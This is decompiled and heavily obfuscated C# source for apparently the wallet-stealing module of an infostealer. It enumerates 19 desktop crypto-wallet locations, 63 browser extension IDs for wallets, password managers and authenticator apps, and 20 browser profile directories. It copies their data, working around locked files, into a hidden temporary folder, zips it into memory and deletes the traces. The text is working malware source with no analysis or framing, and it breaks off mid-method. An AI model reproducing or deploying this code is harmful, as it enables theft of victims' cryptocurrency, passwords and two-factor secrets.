using System;
using System.Collections.Generic;
using System.IO;
using System.IO.Compression;
using System.Linq;
using System.Runtime.CompilerServices;
using BgLgW5NysjaGZjXB8Qf;
using iJGS0KSKPRob5vBdXYQ;
using kmDVaHMryI7Iud0MWO7;

namespace NoName;

public static class Wallet
{
	[CompilerGenerated]
	private sealed class _003C_003Ec__DisplayClass2_0
	{
		public string l3h8Y94b5W;

		private static _003C_003Ec__DisplayClass2_0 dIDGqW3IomJ8bZ0WQp3;

		public _003C_003Ec__DisplayClass2_0()
		{
			jrtxoAM3Ka8sl6FpDcw.VABMchanGb();
			XU91ICSMIUXLwtJ44QM.xR0PMLbeVc();
			base._002Ector();
			int num = 0;
			if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ae02cb81ab734f7ca8b53c8d3c38b40a != 0)
			{
				num = 0;
			}
			switch (num)
			{
			case 0:
				break;
			}
		}

		internal bool uAZ8jaxP87(string folder)
		{
			string text = l3h8Y94b5W;
			char directorySeparatorChar = Path.DirectorySeparatorChar;
			string text2 = directorySeparatorChar.ToString();
			directorySeparatorChar = Path.DirectorySeparatorChar;
			return text.Contains((string)rWUDPq3tycBCoqMDsYf(text2, folder, directorySeparatorChar.ToString()));
		}

		internal static bool PeiDvx3QjwO1dATgrOX()
		{
			return dIDGqW3IomJ8bZ0WQp3 == null;
		}

		internal static _003C_003Ec__DisplayClass2_0 B8TQKH3AnCSY4XWqqTL()
		{
			return dIDGqW3IomJ8bZ0WQp3;
		}

		internal static object rWUDPq3tycBCoqMDsYf(object P_0, object P_1, object P_2)
		{
			return (string?)P_0 + (string?)P_1 + (string?)P_2;
		}
	}

	internal static Wallet mmmCUGpjyZlY8n21JOi;

	public static byte[] ExtractWalletsToMemory()
	{
		int num = 1;
		int num2 = num;
		byte[] result = default(byte[]);
		string text2 = default(string);
		(string, string)[] array4 = default((string, string)[]);
		(string, string)[] array5 = default((string, string)[]);
		(string, string)[] array2 = default((string, string)[]);
		FileStream fileStream = default(FileStream);
		string text9 = default(string);
		string text10 = default(string);
		int num6 = default(int);
		int num8 = default(int);
		string[] array6 = default(string[]);
		string text8 = default(string);
		(string, string) tuple2 = default((string, string));
		string text6 = default(string);
		(string, string) tuple = default((string, string));
		string text7 = default(string);
		int num5 = default(int);
		(string, string)[] array = default((string, string)[]);
		(string, string) tuple3 = default((string, string));
		string text5 = default(string);
		string text4 = default(string);
		bool flag = default(bool);
		string text3 = default(string);
		string text11 = default(string);
		string item = default(string);
		string[] array7 = default(string[]);
		(string, string)[] array3 = default((string, string)[]);
		while (true)
		{
			switch (num2)
			{
			case 2:
				return result;
			case 1:
				text2 = Path.Combine((string)yDYLhUp36Owv6V1EpPY(), Guid.NewGuid().ToString());
				num2 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1b16209f2f554a28b04d58d4b485e52c != 0)
				{
					num2 = 0;
				}
				break;
			default:
			{
				string text = $"{Guid.NewGuid()}.zip";
				string path = (string)CsrMY3pr1xis5ntWB8U(text2, text);
				try
				{
					Directory.CreateDirectory(text2);
					int num3 = 4;
					while (true)
					{
						IL_0047:
						int num4 = num3;
						while (true)
						{
							switch (num4)
							{
							case 4:
							{
								string folderPath = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
								string folderPath2 = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
								string path2 = (string)CsrMY3pr1xis5ntWB8U(Environment.GetFolderPath(Environment.SpecialFolder.UserProfile), "Downloads");
								array4 = new(string, string)[19]
								{
									("Exodus", Path.Combine(folderPath2, "Exodus\\exodus.wallet")),
									("Atomic", Path.Combine(folderPath2, "atomic")),
									("Electrum", (string)CsrMY3pr1xis5ntWB8U(folderPath2, "Electrum\\wallets")),
									("Electrum Portable", Path.Combine(path2, "electrum_data\\wallets")),
									("Bitcoin Core", (string)CsrMY3pr1xis5ntWB8U(folderPath2, "Bitcoin\\wallet.dat")),
									("Ethereum", Path.Combine(folderPath2, "Ethereum\\keystore")),
									("MultiBit", Path.Combine(folderPath2, "MultiBitHD")),
									("Armory", Path.Combine(folderPath2, "Armory")),
									("Jaxx", (string)CsrMY3pr1xis5ntWB8U(folderPath, "Jaxx\\wallets")),
									("Ledger Live", Path.Combine(folderPath2, "Ledger Live")),
									("Coinomi", Path.Combine(folderPath2, "Coinomi\\Coinomi\\wallets")),
									("Binance", (string)CsrMY3pr1xis5ntWB8U(folderPath2, "Binance")),
									("JAXX New Version", Path.Combine(folderPath2, "Jaxx Liberty")),
									("Electrum-LTC", Path.Combine(folderPath2, "Electrum-LTC\\wallets")),
									("ElectronCash", (string)CsrMY3pr1xis5ntWB8U(folderPath2, "ElectronCash\\wallets")),
									("Guarda", Path.Combine(folderPath2, "Guarda")),
									("DashCore", Path.Combine(folderPath2, "Dash\\wallets")),
									("Wasabi", (string)CsrMY3pr1xis5ntWB8U(folderPath2, "Wasabi\\WalletBackups")),
									("Daedalus", Path.Combine(folderPath2, "Daedalus Mainnet"))
								};
								array5 = new(string, string)[63]
								{
									("MetaMask", "nkbihfbeogaeaoehlefnkodbefgpgknn"),
									("1Password", "aeblfdkhhhdcdjpifhhbdiojplfjncoa"),
									("Braavos", "jnlgamecbpmbajjfhmmmlhejkemejdma"),
									("Argent X", "dlcobpjiigpikoobohmabehhmhfoodbb"),
									("Coinhub", "jgaaimajipbpdogpdglhaphldakikgef"),
									("Leap Wallet", "fcfcfllfndlomdhbehjjcoimbgofdncg"),
									("Atomic", "gjnckgkfmgmibbkoficdidcljeaaaheg"),
									("Safepal", "lgmpcpglpngdoalbgeoldeajfclnhafa"),
									("LastPass", "hdokiejnpimakedhajhdlcegeplioahd"),
									("Ronin Wallet", "fnjhmkhhmkbjkkabndcnnogagogbneec"),
									("MultiversX Wallet", "dngmlblcodfobpdpecaadgfbcggfjfnm"),
									("XVerse Wallet", "idnnbdplmphpflfnlkomgpfbpcgelopg"),
									("Havah Wallet", "cnncmdhjacpkmjmkcafchppbnpnhdmon"),
									("Sui Wallet", "opcgpfmipidbgpenhmajoajpbobppdil"),
									("Venom Wallet", "ojggmchlghnjlapmfbnjholfjkiidbch"),
									("Trust Wallet", "egjidjbpglichdcondbcbdnbeeppgdph"),
									("Trust Wallet New", "egjidjbpglichdcondbcbdnbeeppgdph"),
									("MetaMask Edge", "ejbalbakoplchlghecdalmeeeajnimhm"),
									("TronLink", "ibnejdfjmmkpcnlpebklmnkoeoihofec"),
									("OKX", "mcohilncbfahbmgdjkbpemcciiolgcge"),
									("Binance Wallet", "fhbohimaelbohpjbbldcngcnapndodjp"),
									("Yoroi", "ffnbelfdoeiohenkjibnmadjiehjhajb"),
									("Math", "afbcbjpbpfadlkmhmclhkeeodmamcflc"),
									("Coinbase", "hnfanknocfeofbddgcijnmhnfnkdnaad"),
									("EnKrypt", "kkpllkodjeloidieedojogacfhpaihoh"),
									("Wombat", "amkmjjmmflddogmhpjloimipbofnfjih"),
									("NeoLine", "agjpcllnfffaeohgjghnheapbejnbpjg"),
									("Rabby", "acmacodkjbdgmoleebolmdjonilkdbch"),
									("Martian", "efbglgofoippbgcjepnhiblaibcnclgk"),
									("Bitwarden", "nngceckbapebfimnlniiiahkandclblb"),
									("Nami", "lpfcbjknijpeeillifnkikgncikgfhdo"),
									("Petra", "ejjladinnckdgjemekebdpeokbikhfci"),
									("ExodusWeb3", "aholpfdialjgjfhomihkjbmgjidlcdno"),
									("Polkadot.js", "jojhfeoedkpkglbfimdfabpdfjaoolaf"),
									("Talisman", "fijngjgcjhjmmpcmkeiomlglpeiijkld"),
									("Crypto.com", "hifafgmccdpekplomjjkcfgodnhcellj"),
									("Terra Station", "aiifbnbfobpmeekipheeijimdpnlpgpp"),
									("Keplr", "dmkamcknogkgcdfhhbddcghachkejeap"),
									("Sollet", "pjligelplfpbmdlachdpefnfdokedfea"),
									("Auro", "cnmamaachppnkjgnildpdmkaakejnhae"),
									("Polymesh", "jojhfeoedkpkglbfimdfabpdfjaoolaf"),
									("ICONex", "flpiciilemghbmfalicajoolhkkenfel"),
									("Nabox", "nkngmmbpbneeakbhmallacbfifgbd"),
									("Temple", "ookjlbkiijinhpmnjffcofjonbfbgaoc"),
									("TezBox", "mnfifefkajgofkcjkemidiaecocnkjeh"),
									("Hycon Lite Client", "bcopgchhojmggmffilplmbdicgaihlkp"),
									("ZilPay", "klnaejjgbibmhlephnhpmaofohgkpgkd"),
									("Coin98", "aeachknmefphepccionboohckonoeemg"),
									("Authenticator", "bhghoamapcdpbohphigoooaddinpkbai"),
									("Cyano", "dkdedlpgdmmkkfjabffeganieamfklkm"),
									("Byone", "nlgbhdfgdhgbiamfdfmbikcdghidoadd"),
									("OneKey", "jnmbobjmhlngoefaiojfljckilhhlhcj"),
									("Solflare", "bhhhlbepdkbapadjdnnojkbgioiodbic"),
									("Magic Eden", "mkpegjkblkkefacfnmkajcjmabijhclg"),
									("Backpack", "aflkmfhebedbjioipglgcbcmnbpgliof"),
									("Authy", "gaedmjdfmmahhbjefcbgaolhig"),
									("EOS Authenticator", "fpabdmjmldajnkijknogckkhlmbnfiog"),
									("GAuth Authenticator", "ilgcnhelpchnceeipipijaljkblbcobl"),
									("Phantom", "bfnaelmomeimhlpmgjnjophhpkkoljpa"),
									("UniSat", "ppbibelpcjmhbdihakflkdcoccbgbkpo"),
									("Rainbow", "opfgelmcmbiajamepnmloijbpoleiama"),
									("Bitget Wallet", "jiidiaalihmmhddjgbnbgdfflelocpak"),
									("MetaMask Mozilla", "webextension@metamask.io")
								};
								array2 = new(string, string)[20]
								{
									("Chrome", (string)CsrMY3pr1xis5ntWB8U(folderPath, "Google\\Chrome\\User Data")),
									("Chrome Beta", (string)CsrMY3pr1xis5ntWB8U(folderPath, "Google\\Chrome Beta\\User Data")),
									("Opera", Path.Combine(folderPath2, "Opera Software\\Opera Stable")),
									("Opera GX", Path.Combine(folderPath2, "Opera Software\\Opera GX Stable")),
									("Edge", Path.Combine(folderPath, "Microsoft\\Edge\\User Data")),
									("Brave", Path.Combine(folderPath, "BraveSoftware\\Brave-Browser\\User Data")),
									("EpicPrivacyBrowser", Path.Combine(folderPath, "Epic Privacy Browser\\User Data")),
									("Vivaldi", (string)CsrMY3pr1xis5ntWB8U(folderPath, "Vivaldi\\User Data")),
									("Maxthon", (string)CsrMY3pr1xis5ntWB8U(folderPath, "Maxthon\\Application\\User Data")),
									("Iridium", Path.Combine(folderPath, "Iridium\\User Data")),
									("AVG Secure Browser", Path.Combine(folderPath, "AVG\\Browser\\User Data")),
									("QQBrowser", Path.Combine(folderPath, "Tencent\\QQBrowser\\User Data")),
									("360Browser", Path.Combine(folderPath, "360Browser\\Browser\\User Data")),
									("ZiNiao Browser", Path.Combine(folderPath, "ZiNiao Browser\\User Data")),
									("CentBrowser", Path.Combine(folderPath, "CentBrowser\\User Data")),
									("Chedot", (string)CsrMY3pr1xis5ntWB8U(folderPath, "Chedot\\User Data")),
									("CocCoc", Path.Combine(folderPath, "CocCoc\\Browser\\User Data")),
									("Mozilla Firefox", Path.Combine(folderPath2, "Mozilla\\Firefox")),
									("Waterfox", Path.Combine(folderPath2, "Waterfox")),
									("Pale Moon", Path.Combine(folderPath2, "Moonchild Productions\\Pale Moon"))
								};
								num4 = 3;
								continue;
							}
							case 8:
								try
								{
									ZipArchive zipArchive = new ZipArchive(fileStream, ZipArchiveMode.Create, leaveOpen: true);
									try
									{
										array6 = (string[])o3VQpYpkwxUodNqYrik(text2, "*", SearchOption.AllDirectories);
										num6 = 0;
										while (true)
										{
											IL_019a:
											int num9;
											if (num6 >= array6.Length)
											{
												num9 = 0;
												if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_fa696acb46434152bc843d7fd4ea66e4 == 0)
												{
													num9 = 0;
												}
											}
											else
											{
												text9 = array6[num6];
												num9 = 3;
											}
											while (true)
											{
												switch (num9)
												{
												case 3:
													text10 = text9.Substring(Why4sCpPZp5tDXQDBU4(text2) + 1);
													num9 = 1;
													if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0ecd11186c6a42fcaf4127e3397d2103 == 0)
													{
														num9 = 1;
													}
													continue;
												case 1:
													try
													{
														Stream stream = ((ZipArchiveEntry)HO3qPHpVfUKiiOAin3t(zipArchive, text10)).Open();
														int num10 = 0;
														if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_097f6095eb29451384d9f57394f0cbbe != 0)
														{
															num10 = 0;
														}
														switch (num10)
														{
														default:
															try
															{
																FileStream fileStream2 = new FileStream(text9, FileMode.Open, FileAccess.Read);
																int num11 = 0;
																if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_eb3a15d58c584d2b94de1658e296d4b2 == 0)
																{
																	num11 = 0;
																}
																switch (num11)
																{
																default:
																	try
																	{
																		fileStream2.CopyTo(stream);
																	}
																	finally
																	{
																		if (fileStream2 != null)
																		{
																			int num12 = 0;
																			if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_502b7b184ca4464fa12144aa7f2eb1e4 != 0)
																			{
																				num12 = 0;
																			}
																			switch (num12)
																			{
																			default:
																				((IDisposable)fileStream2).Dispose();
																				break;
																			}
																		}
																	}
																	break;
																}
															}
															finally
															{
																if (stream == null)
																{
																	int num13 = 0;
																	if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6d42ef378ba34dae959fbb44b007a68f == 0)
																	{
																		num13 = 0;
																	}
																	switch (num13)
																	{
																	case 0:
																		break;
																	}
																}
																else
																{
																	((IDisposable)stream).Dispose();
																}
															}
															break;
														}
													}
													catch (Exception)
													{
													}
													goto IL_035a;
												case 2:
													goto IL_035a;
												case 0:
													break;
												}
												break;
												IL_035a:
												num6++;
												goto IL_019a;
											}
											break;
										}
									}
									finally
									{
										if (zipArchive != null)
										{
											int num14 = 0;
											if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9c609351723746c3acf0c81bb30a638d != 0)
											{
												num14 = 0;
											}
											switch (num14)
											{
											default:
												HfoKckpexvdYKFmWSUW(zipArchive);
												break;
											}
										}
									}
								}
								finally
								{
									if (fileStream != null)
									{
										((IDisposable)fileStream).Dispose();
										int num15 = 0;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d105e99737da43778cb5a2490a8aa075 != 0)
										{
											num15 = 0;
										}
										switch (num15)
										{
										case 0:
											break;
										}
									}
								}
								result = File.ReadAllBytes(path);
								goto end_IL_004b;
							case 31:
								num6++;
								num4 = 12;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_453f9ef766784730b443399b79e99c1d == 0)
								{
									num4 = 25;
								}
								continue;
							case 11:
								if (num8 >= array6.Length)
								{
									num4 = 17;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_21971cf0b6d74b44819a931d80f1ffb6 == 0)
									{
										num4 = 10;
									}
									continue;
								}
								text8 = array6[num8];
								if (D9C1jCp0mmViOXlnRd5(tuple2.Item1, "Opera"))
								{
									num3 = 19;
									break;
								}
								goto case 35;
							case 28:
								try
								{
									Directory.CreateDirectory(text6);
									dDgNWWKDiB(tuple.Item2, text7, _0020: false);
									int num7 = 0;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0ecd11186c6a42fcaf4127e3397d2103 == 0)
									{
										num7 = 0;
									}
									switch (num7)
									{
									case 0:
										break;
									}
								}
								catch (Exception)
								{
								}
								goto case 31;
							case 5:
								if (num5 >= array.Length)
								{
									num3 = 27;
									break;
								}
								goto case 26;
							case 26:
								tuple3 = array[num5];
								text5 = Path.Combine(text4, tuple3.Item2);
								num4 = 16;
								continue;
							case 30:
								num5++;
								goto case 5;
							case 22:
								text6 = (string)CsrMY3pr1xis5ntWB8U(text2, tuple.Item1);
								text7 = (string)CsrMY3pr1xis5ntWB8U(text6, Path.GetFileName(tuple.Item2));
								num4 = 28;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_e75b364a9cc84cb6bf86157be33c465a != 0)
								{
									num4 = 25;
								}
								continue;
							case 33:
								flag = wIHoEspqoadol3c0sv2(tuple.Item1, "Daedalus");
								num4 = 34;
								continue;
							case 12:
								try
								{
									if (!flag)
									{
										OmTND71LWm(tuple.Item2, text3, _0020: false);
										int num16 = 1;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9c609351723746c3acf0c81bb30a638d != 0)
										{
											num16 = 1;
										}
										switch (num16)
										{
										case 1:
											goto end_IL_0879;
										}
									}
									OmTND71LWm(tuple.Item2, text3, _0020: false, new string[2] { "chain", "Logs" }, new string[1] { "stake-pools.sqlite" });
									end_IL_0879:;
								}
								catch (Exception)
								{
								}
								goto case 31;
							case 29:
								text11 = (tuple3.Item1 + "_" + tuple2.Item1 + "_" + text8).TrimEnd(new char[1] { '_' });
								num4 = 24;
								continue;
							case 10:
							case 36:
								if (WSiKjZpo5jOm2in2MQX(text4))
								{
									array = array5;
									num5 = 0;
									num4 = 5;
									continue;
								}
								goto case 27;
							case 3:
								num6 = 0;
								goto IL_0b9f;
							case 9:
							case 17:
								num6++;
								goto IL_0b9f;
							case 6:
								item = tuple2.Item2;
								num4 = 1;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_08155fd7a61e4e32942ac779c904a78e != 0)
								{
									num4 = 0;
								}
								continue;
							case 13:
								fileStream = new FileStream(path, FileMode.Create);
								num4 = 8;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_3917a116a02d48d1875b5fd9d8d7bb3c == 0)
								{
									num4 = 0;
								}
								continue;
							case 24:
							{
								string text12 = (string)CsrMY3pr1xis5ntWB8U(text2, text11);
								try
								{
									OmTND71LWm(text5, text12, _0020: true, new string[1] { "lost" });
								}
								catch (Exception)
								{
								}
								goto case 30;
							}
							case 32:
								if (!tuple2.Item1.Contains("Opera") && !tuple2.Item1.Contains("Opera GX"))
								{
									array7 = VfhNEWQItA(item);
									num4 = 18;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_898275628a3b43838501573598b6b1fd == 0)
									{
										num4 = 15;
									}
									continue;
								}
								array7 = new string[1] { D9C1jCp0mmViOXlnRd5(tuple2.Item1, "Opera GX") ? "" : "Default" };
								goto case 18;
							case 19:
								if (!tuple2.Item1.Contains("Opera GX"))
								{
									text4 = Path.Combine(item, text8, "Local Extension Settings");
									goto case 10;
								}
								goto case 35;
							case 27:
								num8++;
								goto case 11;
							case 18:
								array6 = array7;
								num8 = 0;
								num3 = 11;
								break;
							case 1:
								if (!WSiKjZpo5jOm2in2MQX(item))
								{
									num4 = 0;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_265064fda61f4798aee4a86bfe0838b9 != 0)
									{
										num4 = 9;
									}
									continue;
								}
								goto case 32;
							case 25:
							case 37:
								if (num6 < array3.Length)
								{
									tuple = array3[num6];
									num4 = 12;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_93767795ab8c4dca9bcf8000910a7fcd != 0)
									{
										num4 = 33;
									}
								}
								else
								{
									num4 = 23;
								}
								continue;
							case 15:
								if (Directory.Exists(tuple.Item2))
								{
									num4 = 21;
									continue;
								}
								goto case 31;
							case 34:
								if (File.Exists(tuple.Item2))
								{
									num4 = 22;
									continue;
								}
								goto case 15;
							case 20:
								result = Array.Empty<byte>();
								num4 = 14;
								continue;
							case 2:
								text4 = Path.Combine(item, text8, "Local Extension Settings");
								num4 = 10;
								continue;
							case 23:
								if (((Array)o3VQpYpkwxUodNqYrik(text2, "*", SearchOption.AllDirectories)).Length != 0)
								{
									num4 = 13;
									continue;
								}
								goto case 20;
							case 16:
								if (WSiKjZpo5jOm2in2MQX(text5))
								{
									num4 = 10;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1cf707a306354b369d4e8615759843cd == 0)
									{
										num4 = 29;
									}
									continue;
								}
								goto case 30;
							case 7:
								if (!D9C1jCp0mmViOXlnRd5(tuple2.Item1, "Waterfox"))
								{
									num4 = 0;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_3a8dbd52a6c8440d964257de89bc9c71 == 0)
									{
										num4 = 0;
									}
									continue;
								}
								goto IL_13df;
							case 38:
								text4 = Path.Combine(item, "Local Extension Settings");
								num4 = 36;
								continue;
							default:
								if (!tuple2.Item1.Contains("Pale Moon"))
								{
									goto case 6;
								}
								goto IL_13df;
							case 35:
								if (tuple2.Item1.Contains("Opera GX"))
								{
									num4 = 38;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_a87654cc340049c4956efba28ed423ae == 0)
									{
										num4 = 37;
									}
									continue;
								}
								goto case 2;
							case 21:
								text3 = (string)CsrMY3pr1xis5ntWB8U(text2, tuple.Item1);
								num4 = 12;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_a620c6834f464ec6b7d7d8deb5e87221 != 0)
								{
									num4 = 10;
								}
								continue;
							case 14:
								goto end_IL_004b;
								IL_0b9f:
								if (num6 >= array2.Length)
								{
									array3 = array4;
									num6 = 0;
									num4 = 37;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1047d74e9701481e8cfd57a80e444648 == 0)
									{
										num4 = 19;
									}
									continue;
								}
								tuple2 = array2[num6];
								if (!D9C1jCp0mmViOXlnRd5(tuple2.Item1, "Firefox"))
								{
									num3 = 7;
									break;
								}
								goto IL_13df;
								IL_13df:
								vTWNddvZNd(tuple2, text2, array5);
								goto case 9;
							}
							goto IL_0047;
							continue;
							end_IL_004b:
							break;
						}
						break;
					}
				}
				catch (Exception)
				{
					result = Array.Empty<byte>();
					int num17 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_e9dfee1e65d042e48cbd938650e0e4a5 == 0)
					{
						num17 = 0;
					}
					switch (num17)
					{
					case 0:
						break;
					}
				}
				finally
				{
					try
					{
						if (Directory.Exists(text2))
						{
							Directory.Delete(text2, recursive: true);
							int num18 = 0;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_e9dfee1e65d042e48cbd938650e0e4a5 == 0)
							{
								num18 = 0;
							}
							switch (num18)
							{
							case 0:
								break;
							}
						}
					}
					catch (Exception)
					{
					}
				}
				goto case 2;
			}
			}
		}
	}

	private static void dDgNWWKDiB(string P_0, string P_1, bool P_2)
	{
		try
		{
			v3gT9NpwL86K6X5E2Mx(P_0, P_1, true);
		}
		catch (IOException)
		{
			bool flag = !P_2;
			byte[] array = FVb5loNCBUi0ayNyF1p.gvNNhjiRbp(P_0, flag);
			if (array == null)
			{
				return;
			}
			int num = 0;
			if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_27e2f97a6a454f4198de39f3e988ae97 == 0)
			{
				num = 0;
			}
			while (true)
			{
				switch (num)
				{
				case 1:
					return;
				}
				File.WriteAllBytes(P_1, array);
				num = 1;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_a1e8f5474e7a4cc88e7b7e56eb832d22 == 0)
				{
					num = 0;
				}
			}
		}
		catch (Exception)
		{
		}
	}

	private static void OmTND71LWm(string P_0, string P_1, bool P_2, string[] P_3 = null, string[] P_4 = null)
	{
		int num = 10;
		_003C_003Ec__DisplayClass2_0 _003C_003Ec__DisplayClass2_ = default(_003C_003Ec__DisplayClass2_0);
		string[] files = default(string[]);
		int num3 = default(int);
		string fileName = default(string);
		string text = default(string);
		string path = default(string);
		while (true)
		{
			int num2 = num;
			while (true)
			{
				switch (num2)
				{
				case 10:
					goto end_IL_0019;
				default:
					_003C_003Ec__DisplayClass2_ = new _003C_003Ec__DisplayClass2_0();
					_003C_003Ec__DisplayClass2_.l3h8Y94b5W = files[num3];
					if (P_3 != null)
					{
						num2 = 1;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_dbe92a4d709649ae94af33da55439deb == 0)
						{
							num2 = 1;
						}
						continue;
					}
					goto case 7;
				case 3:
					if (num3 >= files.Length)
					{
						return;
					}
					goto default;
				case 7:
					fileName = Path.GetFileName(_003C_003Ec__DisplayClass2_.l3h8Y94b5W);
					num2 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_8a169cd933d7455b80de4a451953602a != 0)
					{
						num2 = 4;
					}
					continue;
				case 4:
					if (P_4 != null)
					{
						num2 = 2;
						continue;
					}
					goto IL_004f;
				case 9:
					files = Directory.GetFiles(P_0, "*", SearchOption.AllDirectories);
					num3 = 0;
					goto case 3;
				case 1:
					if (P_3.Any(_003C_003Ec__DisplayClass2_.uAZ8jaxP87))
					{
						num2 = 8;
						continue;
					}
					goto case 7;
				case 2:
					if (P_4.Contains(fileName))
					{
						break;
					}
					goto IL_004f;
				case 6:
					vggeZdpdhixsES0mDuO(_003C_003Ec__DisplayClass2_.l3h8Y94b5W, text, P_2);
					break;
				case 5:
					text = Path.Combine(P_1, path);
					ILXnmMpDM1xebcVkUAW(Path.GetDirectoryName(text));
					num2 = 3;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_a2037e2ddb464e04b1af571f46b721d9 != 0)
					{
						num2 = 6;
					}
					continue;
				case 8:
					break;
					IL_004f:
					path = (string)s09hGspWDcBTPuy4CPG(_003C_003Ec__DisplayClass2_.l3h8Y94b5W, Why4sCpPZp5tDXQDBU4(P_0) + 1);
					num2 = 5;
					continue;
				}
				num3++;
				num2 = 3;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_30f578e94a0f44679ce3bd7f605d71aa == 0)
				{
					num2 = 3;
				}
				continue;
				end_IL_0019:
				break;
			}
			Directory.CreateDirectory(P_1);
			num = 9;
		}
	}

	private static void vTWNddvZNd((string, string) P_0, string P_1, (string, string)[] P_2)
	{
		string path = Path.Combine(P_0.Item2, "profiles.ini");
		if (!File.Exists(path))
		{
			return;
		}
		try
		{
			string[] array = File.ReadAllLines(path);
			foreach (string text in array)
			{
				if (!text.StartsWith("Path="))
				{
					continue;
				}
				string text2 = text.Substring("Path=".Length);
				string text3 = (Path.IsPathRooted(text2) ? text2 : Path.Combine(P_0.Item2, text2));
				if (!Directory.Exists(text3))
				{
					continue;
				}
				string text4 = Path.Combine(text3, "extensions");
				if (!Directory.Exists(text4))
				{
					continue;
				}
				for (int j = 0; j < P_2.Length; j++)
				{
					(string, string) tuple = P_2[j];
					string text5 = Path.Combine(text4, tuple.Item2) + ".xpi";
					if (!File.Exists(text5))
					{
						text5 = Path.Combine(text4, "@" + tuple.Item1.ToLower().Replace(" ", "") + ".xpi");
					}
					if (File.Exists(text5))
					{
						string text6 = Path.Combine(P_1, tuple.Item1 + "_" + P_0.Item1 + "_" + Path.GetFileName(text3));
						string text7 = Path.Combine(text6, tuple.Item1 + ".xpi");
						try
						{
							Directory.CreateDirectory(text6);
							dDgNWWKDiB(text5, text7, _0020: true);
						}
						catch (Exception)
						{
						}
					}
				}
			}
		}
